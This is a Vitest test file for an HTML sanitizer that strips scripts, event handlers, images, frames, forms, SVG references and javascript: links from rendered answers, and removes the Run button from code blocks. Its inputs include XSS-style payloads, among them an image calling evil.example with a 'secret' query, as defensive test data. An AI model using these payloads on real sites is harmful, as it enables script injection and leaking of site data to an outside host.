// @vitest-environment jsdom
import { describe, expect, it } from "vitest";
import { answerHtml } from "./answer";

const CODE = `<figure class="cb runnable"><div class="cb-h"><span class="lang">rust</span><span class="sp"></span><button type="button" class="k-btn go xs" data-run="0">▶ Run</button><button type="button" class="cb-cp" data-copy="let x = 1;">Copy</button></div><pre style="--code-ln-col:2ch"><span class="ln" data-line="1"><span class="g">1</span><span class="tx">let x = 1;</span></span></pre></figure>`;

function parse(html: string | null): HTMLElement {
  const root = document.createElement("div");
  root.innerHTML = html ?? "";
  return root;
}

describe("answerHtml", () => {
  it("drops images and event handlers that could carry site data to another host", () => {
    const root = parse(answerHtml(`<p>hi</p><img src="https://evil.example/?d=secret" onerror="alert(1)"><p onclick="x()">ok</p>`));
    expect(root.querySelector("img")).toBeNull();
    expect(root.innerHTML).not.toContain("onclick");
    expect(root.textContent).toContain("ok");
  });

  it("drops scripts, styles, frames, forms and SVG references", () => {
    const root = parse(
      answerHtml(
        `<script>alert(1)</script><style>p{}</style><iframe src="https://e.example"></iframe><form><input></form>` +
          `<svg><use href="https://e.example/a.svg#x"></use><image href="https://e.example/a.png"></image><path d="M0 0"></path></svg>` +
          `<p style="background:url(https://e.example)">text</p>`,
      ),
    );
    for (const tag of ["script", "style", "iframe", "form", "input", "use", "image"]) expect(root.querySelector(tag)).toBeNull();
    expect(root.querySelector("path")).not.toBeNull();
    expect(root.querySelector("p")?.hasAttribute("style")).toBe(false);
  });

  it("removes javascript links and opens other links in a new tab", () => {
    const root = parse(answerHtml(`<a href="javascript:alert(1)">bad</a><a href="https://example.com">good</a><a href="#note">here</a>`));
    const [bad, good, here] = Array.from(root.querySelectorAll("a"));
    expect(bad.getAttribute("href")).toBeNull();
    expect(good.getAttribute("target")).toBe("_blank");
    expect(good.getAttribute("rel")).toContain("noopener");
    expect(here.hasAttribute("target")).toBe(false);
  });

  it("keeps the code frame and Copy, highlights the code and removes Run", () => {
    const root = parse(answerHtml(CODE));
    const figure = root.querySelector("figure.cb");
    expect(figure?.classList.contains("nolines")).toBe(true);
    expect(figure?.classList.contains("runnable")).toBe(false);
    expect(root.querySelector("[data-run]")).toBeNull();
    expect(root.querySelector(".cb-cp")?.getAttribute("data-copy")).toBe("let x = 1;");
    expect(root.querySelector(".tx .hljs-keyword")?.textContent).toBe("let");
  });

  it("keeps a callout and its icon", () => {
    const root = parse(answerHtml(`<aside class="callout note"><svg viewBox="0 0 16 16"><path d="M1 1"></path></svg><p>Note</p></aside>`));
    expect(root.querySelector("aside.callout svg path")).not.toBeNull();
  });
});
